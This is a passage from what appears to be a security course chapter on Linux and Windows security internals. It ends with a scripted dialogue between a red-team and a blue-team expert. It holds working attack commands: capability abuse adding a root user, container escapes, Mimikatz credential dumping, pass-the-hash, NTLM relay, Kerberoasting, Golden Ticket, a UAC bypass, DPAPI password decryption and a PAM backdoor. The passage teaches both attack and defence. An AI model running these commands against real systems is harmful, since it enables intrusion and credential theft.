# /usr/bin/ping = cap_net_raw+ep
#                               e = effective, p = permitted, i = inheritable

# Check your own capabilities
cat /proc/self/status | grep Cap
# CapInh: 0000000000000000
# CapPrm: 0000000000000000
# CapEff: 0000000000000000
# CapBnd: 000001ffffffffff
# CapAmb: 0000000000000000

# Decode capability bitmask
capsh --decode=000001ffffffffff

# Find files with dangerous capabilities
find / -xdev -type f 2>/dev/null | xargs getcap 2>/dev/null
```

**Exploit path — binary with CAP_DAC_OVERRIDE:**
```bash
# If python3 has CAP_DAC_OVERRIDE:
getcap /usr/bin/python3
# /usr/bin/python3 = cap_dac_override+ep

# You can read any file regardless of permissions
python3 -c "print(open('/etc/shadow').read())"

# Or overwrite /etc/passwd to add a root user
python3 -c "
f = open('/etc/passwd', 'a')
f.write('hacked::0:0:root:/root:/bin/bash\n')
f.close()
"
```

### seccomp

Covered in depth in section 2.3. Additional details:

**seccomp-BPF allows argument filtering:**
```c
// Only allow write() to stdout (fd == 1)
struct sock_filter filter[] = {
    BPF_STMT(BPF_LD|BPF_W|BPF_ABS, offsetof(struct seccomp_data, nr)),
    BPF_JUMP(BPF_JMP|BPF_JEQ|BPF_K, __NR_write, 0, 3),
    BPF_STMT(BPF_LD|BPF_W|BPF_ABS, offsetof(struct seccomp_data, args[0])),
    BPF_JUMP(BPF_JMP|BPF_JEQ|BPF_K, 1, 0, 1),  // args[0] == 1 (stdout)
    BPF_STMT(BPF_RET|BPF_K, SECCOMP_RET_ALLOW),
    BPF_STMT(BPF_RET|BPF_K, SECCOMP_RET_KILL),
};
```

Used by Chrome (most permissive filter), Docker (restrictive default profile blocking ~50 syscalls including `ptrace`, `reboot`, `kexec_load`), systemd services (SystemCallFilter directive).

### Linux Namespaces

**Namespaces** are the kernel mechanism underlying containers. Each namespace type isolates a different aspect of the system. A process inside a namespace sees a different view of a resource than processes outside.

```
Namespace Type | What It Isolates
---------------|----------------------------------------------------------
PID            | Process IDs — processes inside see their own PID tree
                 Process 1 inside namespace is the init of that namespace
                 Cannot see or signal processes outside the namespace
               
Network (net)  | Network interfaces, routing tables, firewall rules, ports
                 Container gets its own lo and eth0; cannot see host interfaces
               
Mount (mnt)    | Filesystem mount table — what filesystems are mounted where
                 Container sees its own root filesystem
               
UTS            | Hostname and NIS domain name — container can have its own hostname
               
IPC            | System V IPC and POSIX message queues
                 Containers cannot access each other's shared memory segments
               
User           | User and group IDs — process can be UID 0 inside namespace
                 while being unprivileged outside (rootless containers)
               
Cgroup         | Cgroup root — containers see only their own cgroup hierarchy
               
Time           | System clock offsets (newer, rarely used)
```

**Docker's default namespace usage:**
- Docker uses PID, Network, Mount, UTS, and IPC namespaces by default
- **User namespaces are NOT used by default** — this means the root inside a Docker container is the same root on the host if there is no user namespace

**Namespace escape attacks:**

If a container runs with `--privileged` flag, it has nearly all capabilities and can escape:
```bash
# Inside a privileged container:
mount /dev/sda1 /mnt     # Mount host filesystem
chroot /mnt              # Change root to host filesystem
# You are now on the host
```

If a container has access to `/var/run/docker.sock`:
```bash
# Inside container with docker.sock access:
docker run -v /:/host --rm -it alpine chroot /host sh
# You just mounted the host root into a new container and got a shell
```

### cgroups

**Control Groups (cgroups)** manage and limit resource usage for groups of processes.

**What cgroups control:**
```
cpu         - CPU time allocation and scheduling priority
memory      - Memory limits (RAM + swap); OOM killer behavior
blkio       - Block I/O bandwidth and IOPS limits
network     - Network I/O limits (via tc/net_cls/net_prio)
cpuset      - Which CPUs/memory nodes a group can use
devices     - Which device files can be read/written/created
pids        - Maximum number of processes in the group
```

**cgroup v2** (unified hierarchy) is the current standard, providing a single hierarchy vs the per-subsystem v1 approach.

```bash
# View current process's cgroup membership
cat /proc/self/cgroup

# View cgroup tree
ls /sys/fs/cgroup/

# Example: limit a process to 100MB RAM
mkdir /sys/fs/cgroup/myapp
echo "104857600" > /sys/fs/cgroup/myapp/memory.max
echo $$ > /sys/fs/cgroup/myapp/cgroup.procs
```

**Resource exhaustion attacks and cgroups:**

Without cgroup limits, a single container can exhaust all available CPU, memory, or file descriptors on the host — affecting all other containers and the host itself. This is the "noisy neighbor" denial of service problem.

Attackers who compromise a container can attempt resource exhaustion to cause OOM kills of other containers (eliminating security tools or making the environment chaotic) or to consume all CPU (cryptomining).

Cgroup limits prevent this by enforcing maximums at the kernel level.

---

## 2.8 Windows Security Architecture Deep Dive

### The Windows Security Model Overview

Windows uses a layered security architecture. User mode and kernel mode are separated by the hardware privilege mechanism, similar to Linux.

```
+=========================================================+
|                     USER MODE                           |
|                                                         |
|  [Win32 Subsystem]  [POSIX Subsystem]  [OS/2 Subsystem]|
|        |                                                |
|  [User Applications: notepad.exe, chrome.exe, ...]     |
|        |                                                |
|  [Security Support Provider Interface (SSPI)]           |
|        |                                                |
|  [LSASS.EXE]  [Services.exe]  [Winlogon.exe]           |
|        |            |               |                   |
|  [LSA]  [SAM]  [Netlogon]  [Kerberos SSP]              |
|                                                         |
+=========================================================+
         |  Win32 API -> Native API (ntdll.dll)
         |  SYSCALL instruction
         v
+=========================================================+
|                    KERNEL MODE                          |
|                                                         |
|  [Executive: I/O Mgr, Object Mgr, Security Ref Monitor]|
|  [Process Manager]  [Memory Manager]  [Cache Manager]   |
|        |                                                |
|  [Kernel: Scheduling, Interrupts, Sync Primitives]      |
|        |                                                |
|  [Hardware Abstraction Layer (HAL)]                     |
|        |                                                |
|  [Device Drivers: Network, Storage, Video, ...]         |
|                                                         |
+=========================================================+
         |
         v
     [ HARDWARE ]
```

### Security Reference Monitor (SRM)

The **Security Reference Monitor** is a kernel component that enforces all access control decisions in Windows. Every time any code tries to access a securable object — a file, a registry key, a process, a thread — the SRM is invoked.

The SRM checks:
1. Does the calling process's **access token** have sufficient privileges?
2. Does the object's **Security Descriptor** (containing the DACL) grant access?

If both checks pass, access is granted. If either fails, access is denied. This is the core of Windows mandatory access control.

### Local Security Authority (LSA) and LSASS

**LSA (Local Security Authority)** is the Windows security subsystem. It is implemented as `lsass.exe` — the Local Security Authority Subsystem Service.

**What LSASS holds in memory (this is why it is targeted):**

```
NTLM hashes         - Hashed user passwords. Can be used for Pass-the-Hash.
Kerberos tickets    - TGTs and service tickets currently in use.
                      Can be extracted and reused (Pass-the-Ticket).
WDigest credentials - On older Windows: CLEARTEXT passwords in memory.
                      Microsoft disabled by default in Windows 8.1/2012R2+
                      but can be re-enabled by attackers via registry key.
DPAPI Master Keys   - Keys for decrypting DPAPI-protected secrets.
LSA secrets         - Service account passwords, cached domain credentials.
NTLM SSP credentials - Credentials used for network authentication.
```

**Mimikatz — the tool that changed everything:**
```
# Mimikatz commands for credential extraction
privilege::debug           # Get SeDebugPrivilege (needed to read LSASS)
sekurlsa::logonpasswords   # Extract credentials from LSASS memory
sekurlsa::tickets          # List Kerberos tickets
sekurlsa::wdigest          # Extract WDigest plaintext passwords
lsadump::sam               # Dump SAM database (local password hashes)
lsadump::lsa /patch        # Dump LSA secrets
lsadump::dcsync /user:krbtgt # DCSync attack: impersonate DC to get any hash
```

**LSA Protection (PPL — Protected Process Light):**

Microsoft introduced Protected Process Light to prevent unauthorized reads of LSASS memory. When PPL is enabled, LSASS runs as a protected process. Even processes running as SYSTEM cannot open it with `PROCESS_VM_READ` unless they are also protected processes signed by Microsoft.

```powershell
# Enable LSA Protection (requires registry change + reboot)
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" `
  -Name "RunAsPPL" -Value 1

# Verify PPL is active
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" | 
  Select RunAsPPL
```

**Bypassing PPL:**
- Load a vulnerable signed driver (BYOVD — Bring Your Own Vulnerable Driver) that allows kernel memory manipulation (e.g., RTCore64.sys, capcom.sys)
- Use a kernel exploit to disable PPL flags in the EPROCESS structure
- Use `MiniDumpWriteDump` from a process with appropriate privileges before PPL was properly enforced
- Tools: PPLdump, Mimidrv (Mimikatz kernel driver), PPLBlade

### Security Account Manager (SAM)

The **SAM (Security Account Manager)** is the Windows local user account database. It stores NT hashes for all local accounts.

**Location:**
```
Registry: HKLM\SAM       (readable only by SYSTEM)
File:     C:\Windows\System32\config\SAM
```

The SAM file on disk is locked while Windows is running. The registry hive is also locked. But shadow copies and backup copies may be accessible.

**NT Hash:**
```
NT Hash = MD4( UTF-16LE( password ) )
```

Critical properties of the NT hash:
- **No salt.** Every user with the same password has the same NT hash. This means a database of hashes can be precomputed (rainbow tables).
- **MD4 is fast.** A single RTX 4090 GPU can crack ~180 billion MD4 hashes per second. Short and common passwords are cracked almost instantly.
- The same hash works for **Pass-the-Hash** — you do not need the plaintext.

**System key (Syskey/Boot key):**
The SAM database is encrypted with a 128-bit key called the boot key (or syskey), which is itself stored in the registry (in obfuscated form across multiple keys).

```bash
# Dumping SAM (offline — boot from external media):
reg save HKLM\SAM C:\temp\SAM.hive
reg save HKLM\SYSTEM C:\temp\SYSTEM.hive
# Transfer files to attacker machine
# Use secretsdump.py or samdump2 to extract hashes

# Or directly with admin access (in-memory):
python3 secretsdump.py -sam SAM.hive -system SYSTEM.hive LOCAL
```

### Windows Access Tokens

When you log in to Windows, the system creates an **access token** for your session. Every process and thread you start gets a copy of (or reference to) this token. The token is the security credential that is checked on every resource access.

**Token contents:**
- User SID (Security Identifier)
- Group SIDs (all groups the user belongs to)
- Privilege list (see below)
- Integrity Level (Low, Medium, High, System)
- Logon session identifier

**Primary Token vs Impersonation Token:**
- **Primary token:** The default token a process runs with.
- **Impersonation token:** A token that a server thread can "borrow" to act on behalf of a client. Allows a service to access resources as the client user rather than as itself.

The impersonation level determines how much the server can do with the token:
- `SecurityAnonymous` — server cannot impersonate at all
- `SecurityIdentification` — server can identify the client but not impersonate
- `SecurityImpersonation` — server can impersonate on the local machine
- `SecurityDelegation` — server can impersonate on remote machines (used in Kerberos delegation)

**Token Privileges — The Attacker's Shopping List:**

```
SeImpersonatePrivilege    - Impersonate a client after authentication
                            The basis of all "Potato" privilege escalation exploits
                            (JuicyPotato, RoguePotato, PrintSpoofer, GodPotato)
                            Any service account (IIS, SQL Server) usually has this

SeDebugPrivilege          - Debug any process owned by any user
                            Allows reading LSASS memory without SeImpersonatePrivilege
                            Allows code injection into SYSTEM processes

SeBackupPrivilege         - Read any file regardless of ACL (backup purposes)
                            Allows reading SAM, SYSTEM, NTDS.dit

SeRestorePrivilege        - Write any file regardless of ACL
                            Can overwrite DLLs, executables loaded by SYSTEM services

SeLoadDriverPrivilege     - Load and unload device drivers (kernel code!)
                            Effectively equals kernel code execution
                            Can be used to load a malicious driver

SeTakeOwnershipPrivilege  - Take ownership of any object
                            Own a file, then modify its ACL, then read/write it

SeCreateTokenPrivilege    - Create access tokens
                            Can create a token with any user/groups/privileges
                            Extremely dangerous if present
```

**Checking and abusing privileges:**
```powershell
# Show current token privileges
whoami /priv

# If SeImpersonatePrivilege is enabled:
# Use PrintSpoofer or GodPotato to escalate to SYSTEM
.\PrintSpoofer.exe -i -c cmd
.\GodPotato.exe -cmd "cmd /c whoami"
```

### NTLM Authentication

**NTLM (NT LAN Manager)** is Microsoft's challenge-response authentication protocol. It is old (introduced with Windows NT) and has well-known weaknesses, but it is still everywhere in enterprise networks because it works without a domain controller for local authentication.

**NTLM Challenge-Response Flow:**

```
CLIENT                                          SERVER
  |                                               |
  |------- NEGOTIATE_MESSAGE (step 1) ----------->|
  |        (Client capabilities, domain, name)    |
  |                                               |
  |<------ CHALLENGE_MESSAGE (step 2) ------------|
  |        (8-byte random nonce = challenge)      |
  |                                               |
  | Client computes:                              |
  | NTLMv1: NT_HASH(password) + challenge -> response
  | NTLMv2: HMAC-MD5(NT_HASH, username+domain+challenge+timestamp) -> response
  |                                               |
  |------- AUTHENTICATE_MESSAGE (step 3) -------->|
  |        (Username, domain, NT response,        |
  |         LM response)                          |
  |                                               |
  |         Server validates (either locally      |
  |         or by asking domain controller)       |
  |                                               |
  |<------ AUTH SUCCESS/FAILURE (step 4) ---------|
```

**Net-NTLMv1 vs Net-NTLMv2:**
- NTLMv1 uses a weaker challenge-response and can be cracked faster
- NTLMv2 adds the client's timestamp to the challenge, preventing replay attacks slightly better, and uses HMAC-MD5 rather than DES
- Neither is truly secure by modern standards

**Pass-the-Hash (PtH):**

Because NTLM only requires the NT hash (not the plaintext password), an attacker who obtains a hash can authenticate:
```bash
# Pass-the-Hash with various tools
python3 smbclient.py -hashes :a87f3a337d73085c45f9416be5787d86 DOMAIN/Administrator@192.168.1.100

# With Mimikatz
sekurlsa::pth /user:Administrator /domain:CORP /ntlm:a87f3a337d73085c45f9416be5787d86 /run:cmd

# With Evil-WinRM
evil-winrm -i 192.168.1.100 -u Administrator -H a87f3a337d73085c45f9416be5787d86
```

**NTLM Relay Attacks:**

Even better than cracking the hash — you can relay the authentication attempt to another server. Responder captures NTLM authentication from clients trying to connect to non-existent or spoofed servers, then relays those credentials to real targets.

```bash
# Step 1: Use Responder to capture NTLM auth attempts
python3 Responder.py -I eth0 -rdwv

# Step 2: Relay captured auth to real target
python3 ntlmrelayx.py -t smb://192.168.1.101 -smb2support
# If target has SMB signing disabled, you get a shell
```

### Kerberos Authentication

**Kerberos** is the default authentication protocol for Active Directory environments. It uses symmetric key cryptography and a trusted third party (the Key Distribution Center — KDC, which runs on domain controllers).

**Kerberos Authentication Flow:**

```
CLIENT                      KDC (Domain Controller)               SERVICE
  |                               |                                  |
  |----AS-REQ-------------------->|                                  |
  |  (username, encrypted         |                                  |
  |   timestamp with user's key)  |                                  |
  |                               |                                  |
  |<---AS-REP---------------------|                                  |
  |  (TGT encrypted with          |                                  |
  |   krbtgt hash,                |                                  |
  |   session key encrypted       |                                  |
  |   with user's key)            |                                  |
  |                               |                                  |
  | (Client stores TGT in memory — the "ticket cache")              |
  |                               |                                  |
  |----TGS-REQ------------------->|                                  |
  |  (TGT + SPN of desired        |                                  |
  |   service + authenticator)    |                                  |
  |                               |                                  |
  |<---TGS-REP--------------------|                                  |
  |  (Service Ticket encrypted    |                                  |
  |   with service account's hash)|                                  |
  |                               |                                  |
  |---(AP-REQ)---------------------------------------------->|      |
  |  (Service Ticket + authenticator)                         |      |
  |                                                           |      |
  |                            Service decrypts ticket        |      |
  |                            with its own hash, verifies    |      |
  |                                                           |      |
  |<--(AP-REP or error)---------------------------------------|      |
```

**Key components:**
- **TGT (Ticket-Granting Ticket):** Issued by the AS (Authentication Service). Proves your identity to the KDC. Encrypted with the `krbtgt` account's hash.
- **Service Ticket (TGS):** Issued by the TGS (Ticket-Granting Service). Grants access to a specific service. Encrypted with the service account's hash.
- **krbtgt:** A special domain account whose hash is used to sign all TGTs. If you have this hash, you can forge TGTs.
- **SPN (Service Principal Name):** Identifies a service instance. Format: `SERVICE/hostname:port`. Used in TGS-REQ to specify which service ticket to request.

**Kerberoasting:**
Any authenticated domain user can request a service ticket for any SPN. The service ticket is encrypted with the service account's NT hash. Take it offline and crack it.

```powershell
# Request service tickets for all SPNs (Kerberoasting)
# PowerView
Get-DomainUser -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv tickets.csv

# Rubeus
.\Rubeus.exe kerberoast /format:hashcat /outfile:hashes.txt

# impacket (from Linux)
python3 GetUserSPNs.py CORP/user:password -dc-ip 192.168.1.1 -request -outputfile hashes.txt

# Crack with hashcat
hashcat -m 13100 hashes.txt wordlist.txt -r rules/best64.rule
```

**Golden Ticket:**
If you obtain the `krbtgt` NT hash (from DCSync or by dumping the DC's NTDS.dit), you can forge TGTs for any user in the domain. These forged tickets are called Golden Tickets.

```
# Generate a Golden Ticket with Mimikatz
kerberos::golden /domain:corp.local /sid:S-1-5-21-xxx /krbtgt:[KRBTGT_HASH] /user:Administrator /id:500

# This gives a TGT for Administrator that works for 10 years
# Works even if the Administrator account is disabled or password is changed
# Only invalidated by rotating krbtgt password TWICE
```

**Pass-the-Ticket:**
Extract Kerberos tickets from LSASS memory and inject them into another session.

```
# Export tickets
.\Rubeus.exe dump /nowrap

# Import ticket into current session
.\Rubeus.exe ptt /ticket:[base64_ticket]

# Or with Mimikatz
sekurlsa::tickets /export
kerberos::ptt [ticket.kirbi]
```

### UAC (User Account Control)

**UAC** was introduced in Windows Vista to prevent malware from silently gaining administrative privileges. When a user is a local administrator, they actually run with two tokens:
1. A **filtered token** (standard user privileges) for normal operations
2. A **full administrator token** for operations that explicitly require elevation

When a program requests elevation (triggers the UAC prompt), Windows asks for confirmation and then uses the full token for that process.

**Microsoft's official stance:** UAC is NOT a security boundary. This means Microsoft does not consider UAC bypass vulnerabilities to be security bugs that warrant a patch. UAC protects against accidental elevation, not against malicious code running in the user's session.

**Why UAC bypass is trivial in many cases:**
- If you are running as a user who IS a local admin, UAC is only protecting against you running processes with your own admin token without a prompt
- Many UAC bypass techniques auto-elevate by abusing trusted Windows binaries that auto-elevate (e.g., `fodhelper.exe`, `eventvwr.exe`, `sdclt.exe`)

```powershell
# Classic UAC bypass via fodhelper registry hijack
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" `
  -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" `
  -Name "(default)" -Value "cmd.exe" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
# cmd.exe opens with elevated token, no UAC prompt
```

**UAC Integrity Levels:**
- Low (AppContainer / sandboxed apps)
- Medium (standard user processes — most things run here)
- High (elevated administrator processes)
- System (SYSTEM account — highest)

### DPAPI (Data Protection API)

**DPAPI** is Windows' transparent encryption API. Applications call `CryptProtectData()` / `CryptUnprotectData()` and Windows handles all key management. The keys are derived from the user's password or the machine identity.

**What DPAPI protects:**
- Chrome, Edge, Firefox (on Windows): saved passwords, cookies, payment info
- Internet Explorer: saved passwords
- WiFi network passwords (`netsh wlan show profiles key=clear` shows them if you are admin)
- Certificate private keys (software-stored)
- Outlook stored credentials
- RDP saved passwords
- Many other application secrets

**How it works:**

```
User Password
    |
    v
PBKDF2/SHA-1 --> PreKey
    |
    v
 PreKey + GUID + Salt --> SHA-1 --> MasterKey (64 bytes)
    |
    v
 MasterKey encrypts data blobs
```

The MasterKey itself is encrypted and stored in:
```
%APPDATA%\Microsoft\Protect\[User SID]\[GUID files]
```

For offline decryption, you need the master key file AND either the user's password or the domain backup key (which the domain controller holds).

**Mimikatz DPAPI commands:**
```
# Dump all DPAPI master keys from LSASS (online, need SeDebugPrivilege)
sekurlsa::dpapi

# Decrypt a blob with a known master key
dpapi::blob /in:encrypted_blob.bin /masterkey:[key_hex]

# Decrypt Chrome passwords (need to find the encrypted DB)
dpapi::chrome /in:"%localappdata%\Google\Chrome\User Data\Default\Login Data"
              /unprotect

# Extract WiFi passwords
dpapi::wifi /unprotect
```

**Domain-joined machines:** The domain controller holds a backup of DPAPI master keys. An attacker with domain admin can request the domain backup key from the DC and decrypt any domain user's DPAPI blobs — including credentials from machines they have never directly accessed.

### Windows Registry Security

The Windows Registry is a hierarchical database of configuration data. It is also an extremely valuable target for attackers.

**Security-critical registry locations:**

```
HKLM\SAM                          - Local user account database (hashes)
                                    Readable only by SYSTEM

HKLM\SECURITY                     - LSA secrets, cached domain credentials
                                    Readable only by SYSTEM

HKLM\SYSTEM\CurrentControlSet\    - Boot configuration, service definitions
Control\Lsa                         Includes LSA Protection, Credential Guard settings

HKLM\SOFTWARE\Microsoft\Windows   - Windows NT policies, security settings
NT\CurrentVersion\

HKLM\SOFTWARE\Microsoft\Windows   - Protected Storage (old credential storage)
NT\CurrentVersion\Winlogon

HKCU\Software\Microsoft\Windows\  - Current user startup programs
CurrentVersion\Run

HKLM\SOFTWARE\Microsoft\Windows\  - All users startup programs
CurrentVersion\Run                   Common persistence location for malware

HKLM\SYSTEM\CurrentControlSet\    - Windows services definitions
Services                             Service DLL path hijacking target

HKLM\SYSTEM\CurrentControlSet\    - COM object registrations
Control\Session Manager\            DLL hijacking via COM object manipulation
KnownDLLs
```

**Registry ACLs:** Every registry key has a security descriptor with a DACL, just like files. Misconfigurations can allow non-admin users to modify service configuration keys, enabling privilege escalation.

```powershell
# Check permissions on a registry key
Get-Acl "HKLM:\SYSTEM\CurrentControlSet\Services\SomeService" | Format-List

# Find registry keys writable by non-admin users (useful for priv esc)
# accesschk.exe from Sysinternals:
accesschk.exe /accepteula -uwks HKLM\System\CurrentControlSet\Services
```

---

## 2.9 Credential Storage Deep Dive

### Linux /etc/shadow

The `/etc/shadow` file stores hashed passwords for Linux users. It replaced storing hashes in `/etc/passwd` (which was world-readable) for security.

```bash
# /etc/shadow format:
username:$algorithm$salt$hash:lastchanged:min:max:warn:inactive:expire:reserved

# Example:
alice:$6$K3Tldgt0$hashvalue...:18983:0:99999:7:::
```

**Password hash format:**
```
$1$   = MD5 (obsolete, weak)
$2a$  = bcrypt
$5$   = SHA-256
$6$   = SHA-512 (most common on modern Linux systems)
$y$   = yescrypt (newer, very strong)
```

**SHA-512 crypt format breakdown:**
```
$6 $ salt $ hash
 ^    ^       ^
 |    |       +-- SHA-512 based stretch of salt+password
 |    +---------- Random salt (up to 16 characters)
 +--------------- Algorithm identifier
```

**Why salts matter:**

Without a salt, every user with the same password has the same hash. An attacker can precompute a table of `hash -> password` mappings (rainbow table) and look up any hash in seconds.

With a salt, each user's hash is unique even if the passwords are identical. The attacker must hash every password with each individual salt — no precomputation is possible. This forces brute-force, which is rate-limited by the hash algorithm's speed.

bcrypt, scrypt, and yescrypt are specifically designed to be slow (configurable work factors), making brute-force attacks extremely time-consuming even with GPUs.

```bash
# Crack /etc/shadow hashes with hashcat
hashcat -m 1800 shadow.txt wordlist.txt   # SHA-512 crypt ($6$)
hashcat -m 3200 shadow.txt wordlist.txt   # bcrypt ($2a$)

# Crack with John the Ripper (handles format detection automatically)
john --wordlist=rockyou.txt shadow.txt
```

**PAM (Pluggable Authentication Modules):**

PAM provides a flexible framework for authentication on Linux. It allows authentication policies to be configured independently of applications.

PAM configuration files are in `/etc/pam.d/`. Each service (ssh, sudo, login) has its own PAM config. The config specifies which modules to use in which order.

Common PAM modules:
- `pam_unix.so` — standard Unix password authentication (reads /etc/shadow)
- `pam_ldap.so` — LDAP authentication
- `pam_google_authenticator.so` — TOTP two-factor authentication
- `pam_faillock.so` — account lockout after failed attempts
- `pam_limits.so` — enforce resource limits from /etc/security/limits.conf

Attackers who have root can modify PAM to accept any password (a classic backdoor technique):
```bash
# Backdoor PAM: add pam_permit.so as sufficient before pam_unix
# This allows any password to succeed for sshd
# echo "auth sufficient pam_permit.so" > /etc/pam.d/sshd
```

### Windows Credential Storage

**NT Hash:** `MD4( UTF-16LE( password ) )` — No salt. Described in section 2.8.

**LSASS Memory:** As described in section 2.8, LSASS holds NT hashes, Kerberos tickets, and (on older/misconfigured systems) plaintext passwords.

**Credential Manager:** Windows stores saved credentials in the Credential Manager:
```
Control Panel -> Credential Manager
%localappdata%\Microsoft\Credentials\  (DPAPI-encrypted)
```

**Cloud Credentials in Environment Variables:**

A widespread real-world issue: developers store cloud provider credentials (AWS, Azure, GCP) in environment variables. These are visible in:
- `/proc/[pid]/environ` on Linux
- The process environment block visible to any admin-level process on Windows
- CI/CD pipeline logs if accidentally printed
- Docker environment variables visible to all container users: `docker inspect [container]`

```bash
# Finding cloud credentials in environment variables
# On a compromised Linux system:
strings /proc/*/environ 2>/dev/null | grep -E '(AWS_|AZURE_|GCP_|SECRET|PASSWORD|TOKEN|KEY)'

# On a Docker host (requires Docker socket access or host access):
docker inspect $(docker ps -q) | grep -A10 '"Env"' | grep -iE '(key|secret|password|token)'
```

The consequence of exposed cloud credentials is often far worse than local system compromise — cloud credentials typically provide access to large amounts of data, many systems, and billing resources.

---

## 🤖 Expert Discussion: Alex & Jordan Go Deep

**Alex:** Red team specialist with 8 years of offensive security experience, specializing in Windows Active Directory attacks and container escape techniques.

**Jordan:** Defensive security engineer with 7 years in enterprise security, building detection pipelines and hardening infrastructure at scale.

---

**Exchange 1: Namespaces and Container Security**

**Alex:** The thing that frustrates me about the container security conversation is how often people conflate "namespace isolation" with "security isolation." I've escaped containers probably a dozen times in the last two years, and in almost every case, namespaces were working exactly as designed. The escape path was almost always a privileged capability, a mounted socket, or a kernel vulnerability. Namespaces give you visibility isolation — the container can't see the host's processes or network — but that's a completely different thing from access control.

**Jordan:** Completely agree, and this is a constant battle I have with engineering teams. They hear "containers are isolated" and they think they're sandboxed like a VM. But even with perfect namespace configuration, the container shares the host kernel. A kernel exploit doesn't care which namespace you're in. CVE-2022-0847 (Dirty Pipe) worked from inside Docker containers with a standard non-privileged configuration. The namespace boundary evaporates the moment you have kernel code execution.

**Alex:** And the capability story is where things get really interesting from an attacker's perspective. The default Docker capability set includes `CAP_NET_RAW`, which lets you do ARP spoofing and ICMP packet crafting. It includes `CAP_SYS_CHROOT`. It includes `CAP_KILL`. None of these are needed for 99% of containerized applications, but they're granted by default because applications developers assume they need them. I can almost always pivot to something useful from the default cap set.

**Jordan:** The thing is, even when you drop all capabilities, you still have the shared kernel surface. seccomp helps a lot here — Docker's default seccomp profile blocks around 50 syscalls, and adding a custom restrictive profile can block most of the kernel attack surface. But generating accurate seccomp profiles for complex applications is genuinely hard. Tools like `syscall2seccomp` and tracing with `strace -c` help, but the operational overhead means most teams never do it. We've had success requiring a risk review for any container deployed without a seccomp profile, which at least forces the conversation.

**Alex:** The User namespace is the thing that could actually help the most and is almost never used in production. If a container runs with user namespaces, UID 0 inside the container maps to an unprivileged UID (say, 100000) on the host. A kernel exploit from inside the container that gives you UID 0 in the namespace gives you UID 100000 on the host — useless. But Docker doesn't enable user namespaces by default, and many runtimes don't support them well with things like volume mounts. There's always a friction cost to real security.

---

**Exchange 2: LSASS Protection — PPL vs Alternatives**

**Jordan:** I pushed hard to enable LSA Protection (PPL) across our Windows fleet. What happened next was educational. Within a week, I had three teams come to me saying their monitoring agents couldn't read LSASS anymore. Turns out, a bunch of EDR vendors hadn't properly gotten their drivers signed to work alongside PPL. So we had a brief period where we had PPL enabled AND our EDR was partially blind. The irony of a security control breaking other security controls.

**Alex:** That's the classic PPL problem. The protection model requires that anything touching LSASS has to be a signed Protected Process, and getting that signing from Microsoft requires going through their WHQL process. Many smaller security vendors haven't done it. But from an offensive perspective, PPL has definitely raised the bar. We can't just `SeDebugPrivilege` our way into LSASS anymore. Now we need a kernel-level primitive, either a vulnerable driver or an exploit.

**Jordan:** The BYOVD (Bring Your Own Vulnerable Driver) situation honestly terrifies me. Attackers have a catalogue of legitimately signed Microsoft or third-party drivers with known kernel vulnerabilities. They drop the driver, exploit it to get kernel read/write, modify the EPROCESS protection flags for LSASS, and suddenly PPL is gone. And because the driver is legitimately signed, driver signing checks don't help. Microsoft's Vulnerable Driver Blocklist helps, but it's always playing catch-up.

**Alex:** The more interesting question is whether PPL is even the right control. Credential Guard is the stronger approach — it moves credentials into a Virtualization Based Security (VBS) enclave where even the kernel can't directly read them. The NTLM hash and Kerberos keys are in a separate Hyper-V-protected memory region. Without a hypervisor escape, even kernel code execution on the host doesn't give you those credentials. In my experience, when Credential Guard is properly deployed, LSASS dumping is largely a dead end. The attack shifts to trying to capture credentials in transit or forcing NTLM downgrade.

**Jordan:** Credential Guard is powerful but has significant compatibility requirements. It needs UEFI, Secure Boot, VT-x/AMD-V, and specific Windows editions. In a large enterprise fleet with machines of varying ages, getting to 100% Credential Guard coverage takes years. So you end up with defense in depth: PPL for the machines that support it, Credential Guard where possible, behavioral detection everywhere. We look for things like process handles to LSASS with suspicious access masks (`PROCESS_VM_READ`) from processes that aren't recognized security tools.

---

**Exchange 3: SELinux vs AppArmor in Enterprise**

**Alex:** Here is my hot take as someone who has bypassed both: neither one actually stops a determined attacker with code execution. What they do is dramatically increase complexity and buy detection time. When I'm operating in an environment with SELinux in enforcing mode, every interesting thing I try to do generates an AVC denial that ends up in the audit log. Even if the operation fails silently to me, the defender has a telltale sign that something unusual happened. The defensive value isn't prevention — it's noise generation for attackers.

**Jordan:** That's more or less how I explain it to management. SELinux in enforcing mode is not a magic shield. What it does is shrink the blast radius of a compromise and create detectable anomalies. If Apache is compromised, SELinux means the attacker can't immediately pivot to reading /etc/shadow or writing to /etc/cron.d. They're confined to what httpd_t is allowed to do. They have to find either a kernel vulnerability, a policy misconfiguration, or a way to pivot to another domain. All of those attempts generate audit events.

**Alex:** The practical challenge I see is policy drift. SELinux policy starts tight, then someone's application breaks because of a missing allow rule, and instead of writing the correct allow rule, they put the domain in permissive mode or slap on `unconfined_t`. Over time you end up with a policy that looks like it's doing something but has enough holes to drive a truck through. I've found unconfined domains in "SELinux environments" many times. At that point the policy is theater.

**Jordan:** AppArmor has the same drift problem but in a different way. Because it's path-based rather than label-based, you can end up in situations where a symlink bypass circumvents a profile. If the profile says `deny /etc/shadow r` but the process can reach the same inode via a different path that isn't in the deny list, the deny doesn't apply. SELinux's label-based approach is more robust there — the label follows the inode, not the path. For a large organization doing serious security, SELinux is the better choice. AppArmor is easier to get started with and easier to write profiles for, which matters for adoption.

**Alex:** The thing I haven't seen discussed enough is the interaction between MAC systems and container runtimes. When you run Docker with SELinux enabled, every container process gets the `container_t` type by default. Every container file gets `container_file_t`. This is good — containers can't escape to the host filesystem via SELinux domains. But it means your carefully crafted custom SELinux policy for a containerized application doesn't get applied unless you go out of your way to set custom labels. Most organizations just leave everything at the default container context and miss the opportunity for fine-grained per-service control.

---

**Exchange 4: Why NTLM Is Still Everywhere**

**Jordan:** I've been trying to block NTLM in our environment for three years. It keeps coming back. You block it in Group Policy, then you find a legacy application that only supports NTLM. You block it at the perimeter, then you discover internal service-to-service communication that uses it. The dependency graph of NTLM in a large enterprise is like trying to remove asbestos from a building that was built with it in the walls. Every room you renovate exposes more of it.

